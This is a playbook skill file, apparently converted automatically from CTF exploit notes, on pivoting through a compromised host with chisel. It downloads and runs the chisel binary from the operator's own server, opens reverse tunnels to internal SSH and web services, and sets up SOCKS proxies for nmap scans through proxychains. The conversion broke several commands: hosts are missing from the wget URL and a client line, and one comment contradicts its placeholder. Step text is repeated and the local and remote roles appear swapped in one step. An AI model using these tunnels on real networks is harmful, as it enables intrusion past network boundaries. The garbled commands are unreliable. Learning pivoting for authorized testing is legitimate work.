---
id: challenge-port-forwarding-with-chisel-93ff84
name: port forwarding with chisel
description: If the remote machine does not have chisel binary, we need to transfer it from local machine (if local machine has the binary).
category: pwn
triggers: [port forwarding with chisel, general, unknown, port, forwarding, chisel]
tools: [nmap, burpsuite, curl, wget, python]
artifacts: [.conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-3884f9d1749e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# port forwarding with chisel

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-3884f9d1749e.json` (`TECH-14A321045B62DADD`)
**Source validation:** `imported`

## When to use

- port forwarding with chisel
- general
- Unknown

## Steps

### 1. Transfer Chisel Binary to Remote Machine

If the remote machine does not have chisel binary, we need to transfer it from local machine (if local machine has the binary).

```bash
# In local machine
python3 -m http.server --directory /path/to/chisel/directory

# In remote machine
wget http://:8000/chisel
chmod +x chisel
./chisel -h
```

### 2. Reverse Port Forwarding

It is useful when we want to access to the host & the port that cannot be directly accessible from local machine. After that, we can access to http://localhost:8090/ in local machine. In short, we can access to http://{target_ip}:8000/ via localhost:8090. Try curl to confirm.

```bash
# In local machine
chisel server -p 9999 --reverse

# In remote machine
# replace {target_ip} with your local ip
chisel client {target_ip}:9999 R:8090:{target_ip}:8000
```

### 3. Reverse Port Forwarding (command 2)

It is useful when we want to access to the host & the port that cannot be directly accessible from local machine. After that, we can access to http://localhost:8090/ in local machine. In short, we can access to http://{target_ip}:8000/ via localhost:8090. Try curl to confirm.

```bash
curl http://localhost:8090

# The result is the content of http://{target_ip}:8000/
```

### 4. Example (SSH)

Assume we want to connect to SSH server (ssh://{target_ip}:22) that cannot be directly accessed from local machine. After that, we can connect to the SSH server from local machine. Run the following command in local machine.

```bash
# In local machine
chisel server -p 9999 --reverse

# In remote machine (assume we want to connect ssh://{target_ip}:22)
chisel client :9999 R:2222:{target_ip}:22
```

### 5. Example (SSH) (command 2)

Assume we want to connect to SSH server (ssh://{target_ip}:22) that cannot be directly accessed from local machine. After that, we can connect to the SSH server from local machine. Run the following command in local machine.

```bash
ssh user@localhost -p 2222
```

### 6. Forward Multiple Ports

After that, we can access to http://localhost:3000 and http://localhost:8000 in local machine.

```bash
# In local machine
chisel server -p 9999 --reverse

# In remote machine
chisel client {target_ip}:9999 R:3000:127.0.0.1:3000 R:8000:127.0.0.1:8000
```

### 7. Forward Dynamic SOCKS Proxy

Then modify /etc/proxychains.conf in local machine. Comment out the line of "socks4".

```bash
# In remote
chisel server -p 9999 --socks5

# In local
chisel client {target_ip}:9999 8000:socks
```

### 8. Forward Dynamic SOCKS Proxy (command 2)

Then modify /etc/proxychains.conf in local machine. Comment out the line of "socks4".

```bash
# /etc/proxychains.conf
...
socks5 127.0.0.1  8000
```

### 9. Reverse Dynamic SOCKS Proxy

It is useful when we want to access to the host & multiple ports that cannot be directly accessible from local machine. After connected, see the chisel server log: Note the 127.0.0.1:1080 and we can paste it for SOCKS proxy settings such as proxhchains and Burp. Modify /etc/proxychains.conf in local machine. Comment out the line of "socks4". To confirm if we can reach the desired host and port, run nmap with proxychains.

```bash
# In local machine
chisel server -p 9999 --reverse --socks5

# In remote machine
chisel client {target_ip}:9999 R:socks
```

### 10. Reverse Dynamic SOCKS Proxy (command 2)

It is useful when we want to access to the host & multiple ports that cannot be directly accessible from local machine. After connected, see the chisel server log: Note the 127.0.0.1:1080 and we can paste it for SOCKS proxy settings such as proxhchains and Burp. Modify /etc/proxychains.conf in local machine. Comment out the line of "socks4". To confirm if we can reach the desired host and port, run nmap with proxychains.

```bash
2024/09/01 00:00:00 server: session#3: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

### 11. Reverse Dynamic SOCKS Proxy (command 3)

It is useful when we want to access to the host & multiple ports that cannot be directly accessible from local machine. After connected, see the chisel server log: Note the 127.0.0.1:1080 and we can paste it for SOCKS proxy settings such as proxhchains and Burp. Modify /etc/proxychains.conf in local machine. Comment out the line of "socks4". To confirm if we can reach the desired host and port, run nmap with proxychains.

```bash
# /etc/proxychains.conf
...
socks5 127.0.0.1 1080
```

### 12. Enable Proxychains Bash

It allows us to execute programs without adding proxychains command before main command.

```bash
proxychains bash

# Run some command without "proxychains" command.
nmap localhost
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
